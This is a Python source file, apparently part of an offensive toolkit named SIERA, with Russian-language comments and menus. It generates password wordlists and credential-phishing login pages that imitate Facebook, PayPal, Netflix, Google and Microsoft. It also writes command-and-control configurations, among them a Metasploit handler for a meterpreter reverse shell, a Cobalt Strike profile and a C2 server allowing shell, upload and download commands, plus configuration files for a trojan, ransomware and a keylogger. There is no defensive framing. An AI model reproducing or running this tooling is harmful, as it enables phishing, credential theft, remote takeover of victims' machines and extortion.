# resources/template_generator.py
import os
import json
import random
import string
from colorama import Fore, Style

class TemplateGenerator:
    def __init__(self):
        self.templates_dir = "resources/templates"
        self.ensure_directories()
    
    def ensure_directories(self):
        """Создание необходимых директорий"""
        dirs = [
            self.templates_dir,
            "resources/wordlists",
            "resources/exploits", 
            "resources/payloads",
            "resources/certificates"
        ]
        
        for dir_path in dirs:
            os.makedirs(dir_path, exist_ok=True)
    
    def generate_wordlist(self, name, size=1000):
        """Генерация словаря паролей"""
        print(f"{Fore.YELLOW}[+] Генерация словаря {name}...{Style.RESET_ALL}")
        
        common_passwords = [
            "123456", "password", "12345678", "qwerty", "123456789",
            "12345", "1234", "111111", "1234567", "dragon",
            "123123", "baseball", "abc123", "football", "monkey",
            "letmein", "696969", "shadow", "master", "666666",
            "qwertyuiop", "123321", "mustang", "1234567890", "michael",
            "654321", "superman", "1qaz2wsx", "7777777", "121212",
            "000000", "qazwsx", "123qwe", "killer", "trustno1",
            "jordan", "jennifer", "zxcvbnm", "asdfgh", "hunter",
            "buster", "soccer", "harley", "batman", "andrew",
            "tigger", "sunshine", "iloveyou", "2000", "charlie",
            "robert", "thomas", "hockey", "ranger", "daniel"
        ]
        
        # Генерация дополнительных паролей
        generated = set(common_passwords)
        
        while len(generated) < size:
            # Простые паттерны
            patterns = [
                lambda: ''.join(random.choices(string.digits, k=6)),  # 6 цифр
                lambda: ''.join(random.choices(string.ascii_lowercase, k=8)),  # 8 букв
                lambda: random.choice(string.ascii_uppercase) + ''.join(random.choices(string.ascii_lowercase, k=7)),  # С заглавной
                lambda: ''.join(random.choices(string.ascii_letters + string.digits, k=10)),  # Случайные
                lambda: random.choice(["password", "admin", "user"]) + ''.join(random.choices(string.digits, k=3)),  # С числами
            ]
            
            for pattern in patterns:
                if len(generated) >= size:
                    break
                generated.add(pattern())
        
        wordlist_path = os.path.join("resources/wordlists", name)
        with open(wordlist_path, 'w') as f:
            for password in generated:
                f.write(password + '\n')
        
        print(f"{Fore.GREEN}[+] Словарь сохранен: {wordlist_path}{Style.RESET_ALL}")
        return list(generated)
    
    def generate_phishing_template(self, service):
        """Генерация фишинговых шаблонов"""
        templates = {
            'facebook': {
                'title': 'Facebook Security Alert',
                'message': 'Your account has unusual activity. Please verify your identity.',
                'fields': ['email', 'password']
            },
            'paypal': {
                'title': 'PayPal Security Check', 
                'message': 'We detected suspicious login attempt. Verify your account.',
                'fields': ['email', 'password']
            },
            'netflix': {
                'title': 'Netflix Sign In',
                'message': 'Please sign in to continue watching.',
                'fields': ['email', 'password']
            },
            'google': {
                'title': 'Google Security Alert',
                'message': 'Suspicious activity detected in your account.',
                'fields': ['email', 'password']
            },
            'microsoft': {
                'title': 'Microsoft Account Security',
                'message': 'Verify your identity to secure your account.',
                'fields': ['email', 'password']
            }
        }
        
        if service not in templates:
            print(f"{Fore.RED}[-] Шаблон для {service} не найден{Style.RESET_ALL}")
            return None
        
        template_data = templates[service]
        html_template = f'''
<!DOCTYPE html>
<html>
<head>
    <title>{template_data['title']}</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 40px; }}
        .container {{ max-width: 400px; margin: 0 auto; }}
        .form-group {{ margin-bottom: 15px; }}
        input[type="text"], input[type="password"] {{
            width: 100%; padding: 10px; margin: 5px 0;
        }}
        button {{ background: #1877f2; color: white; padding: 10px; border: none; width: 100%; }}
    </style>
</head>
<body>
    <div class="container">
        <h2>{template_data['title']}</h2>
        <p>{template_data['message']}</p>
        <form method="POST" action="/submit">
            {"".join([f'<div class="form-group"><input type="{"password" if field == "password" else "text"}" name="{field}" placeholder="{field.capitalize()}"></div>' for field in template_data['fields']])}
            <button type="submit">Verify Account</button>
        </form>
    </div>
</body>
</html>
'''
        
        template_path = os.path.join(self.templates_dir, f"{service}_phish.html")
        with open(template_path, 'w') as f:
            f.write(html_template)
        
        print(f"{Fore.GREEN}[+] Фишинговый шаблон сохранен: {template_path}{Style.RESET_ALL}")
        return template_path
    
    def generate_c2_config(self, config_type):
        """Генерация конфигурации C2 сервера"""
        configs = {
            'metasploit': '''
# Metasploit resource file
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 4444
set ExitOnSession false
exploit -j -z
''',
            'cobalt_strike': '''
# Cobalt Strike profile
http-certificate {
    set keystore "cobaltstrike.store";
    set password "password";
    set alias "cobaltstrike";
}

http-config {
    set headers "Date, Server, Content-Length, Keep-Alive, Connection, Content-Type";
    set header "Server" "Apache";
    set header "Content-Type" "text/plain; charset=UTF-8";
}
''',
            'custom_python': '''
# Python C2 Server Configuration
{
    "server": {
        "host": "0.0.0.0",
        "port": 4444,
        "ssl_enabled": true
    },
    "agents": {
        "checkin_interval": 60,
        "max_agents": 1000
    },
    "commands": {
        "allowed": ["shell", "download", "upload", "screenshot"]
    }
}
'''
        }
        
        if config_type not in configs:
            print(f"{Fore.RED}[-] Конфиг для {config_type} не найден{Style.RESET_ALL}")
            return None
        
        config_path = os.path.join(self.templates_dir, f"c2_{config_type}.conf")
        with open(config_path, 'w') as f:
            f.write(configs[config_type])
        
        print(f"{Fore.GREEN}[+] C2 конфиг сохранен: {config_path}{Style.RESET_ALL}")
        return config_path
    
    def generate_malware_config(self, malware_type):
        """Генерация конфигурации для вредоносов"""
        configs = {
            'trojan': {
                "c2_server": "your-server.com",
                "c2_port": 443,
                "reconnect_delay": 60,
                "persistence": True,
                "anti_analysis": True
            },
            'ransomware': {
                "encryption_key": "generate_random_key",
                "ransom_note": "Your files have been encrypted...",
                "payment_address": "bitcoin_address_here",
                "file_extensions": [".doc", ".pdf", ".jpg", ".png", ".xlsx"]
            },
            'keylogger': {
                "log_file": "system_log.txt",
                "upload_interval": 300,
                "email_report": True,
                "screenshot_interval": 60
            }
        }
        
        if malware_type not in configs:
            print(f"{Fore.RED}[-] Конфиг для {malware_type} не найден{Style.RESET_ALL}")
            return None
        
        config_path = os.path.join(self.templates_dir, f"{malware_type}_config.json")
        with open(config_path, 'w') as f:
            json.dump(configs[malware_type], f, indent=4)
        
        print(f"{Fore.GREEN}[+] Конфиг вредоноса сохранен: {config_path}{Style.RESET_ALL}")
        return config_path
    
    def template_menu(self):
        """Меню генератора шаблонов"""
        while True:
            print(f'''
{Fore.MAGENTA}ГЕНЕРАТОР ШАБЛОНОВ SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} Генерация словарей
{Fore.GREEN}[02]{Style.RESET_ALL} Фишинговые шаблоны
{Fore.GREEN}[03]{Style.RESET_ALL} C2 конфигурации
{Fore.GREEN}[04]{Style.RESET_ALL} Конфиги вредоносов
{Fore.GREEN}[05]{Style.RESET_ALL} Эксплойт шаблоны

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите тип:{Style.RESET_ALL} ")
            
            if choice == '01':
                name = input("Имя словаря: ") or "common_passwords.txt"
                size = int(input("Размер (1000): ") or "1000")
                self.generate_wordlist(name, size)
                input("Нажмите Enter...")
                
            elif choice == '02':
                service = input("Сервис (facebook/paypal/netflix): ")
                self.generate_phishing_template(service)
                input("Нажмите Enter...")
                
            elif choice == '03':
                config_type = input("Тип (metasploit/cobalt_strike/custom_python): ")
                self.generate_c2_config(config_type)
                input("Нажмите Enter...")
                
            elif choice == '04':
                malware_type = input("Тип (trojan/ransomware/keylogger): ")
                self.generate_malware_config(malware_type)
                input("Нажмите Enter...")
                
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
